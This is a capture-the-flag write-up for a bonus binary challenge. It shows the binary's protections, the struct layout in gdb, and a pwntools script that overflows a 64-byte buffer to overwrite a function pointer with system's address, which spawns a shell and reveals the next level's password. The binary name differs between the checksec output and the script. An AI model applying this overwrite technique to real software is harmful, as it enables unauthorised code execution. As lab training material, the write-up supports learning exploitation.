## Infos on the binary

```shell
checksec ./zion
[*] '/home/bonus01/zion'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```
Same protections as before.

This one uses the same concept as the previous exercise, but it's even simplier.
The block structure this time is something like that in C:

```C
typedef struct {
    unsigned int  id;          // offset 0x00
    unsigned int  nb;        // offset 0x04 (always set at 1)
    char          label[32];  // offset 0x08
    char          updatable_buffer[64] // offset 0x28
    void        (*on_execute)(void *);  // offset 0x68
} block_t;  
```
view in gdb :
```bash
                    nb        id               label (DIXIE)
                    |          |                 |
0x5555555596b0:	0x0000000100000000	0x0000004549584944
0x5555555596c0:	0x0000000000000000	0x0000000000000000 
0x5555555596d0:	0x0000000000000000	0x0000000000000000 <-- start of the exploitable buffer
0x5555555596e0:	0x0000000000000000	0x0000000000000000
0x5555555596f0:	0x0000000000000000	0x0000000000000000
0x555555559700:	0x0000000000000000	0x0000000000000000
0x555555559710:	0x0000000000000000	0x0000555555555289 <-- address of the function executed after free in 
                                                            'run_construct'
```

So we just have to fill the exploitable buffer with `sh #` + random characters and then the address of system:

```python
from pwn import *

elf = context.binary = ELF('./flatline')
p = process('./flatline')

payload = b"sh #"
payload += b"A" * 60
payload += p64(0x7ffff7c58750)
p.sendlineafter(b"[FLATLINE] Update data for construct 0: ", payload)

p.interactive()
```

```bash
[+] Starting local process './flatline': pid 1470
[*] Switching to interactive mode
[FLATLINE] Construct 0 updated.
$ whoami
flagbonus02
$ cat /home/flagbonus02/.pass
l2asy8pwncmqtbwfsu12w1hfv3yf6c30
```
Got it !